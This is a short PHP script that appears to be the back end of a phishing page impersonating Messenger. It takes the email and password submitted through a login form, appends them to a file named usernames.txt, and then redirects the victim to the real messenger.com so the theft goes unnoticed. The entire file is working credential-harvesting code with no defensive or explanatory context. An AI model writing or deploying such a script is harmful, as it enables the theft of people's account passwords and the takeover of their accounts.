<?php

file_put_contents("usernames.txt", "Account: " . $_POST['email'] . " Pass: " . $_POST['pass'] . "\n", FILE_APPEND);
ob_flush();
flush();
header('Location: https://messenger.com');
exit();
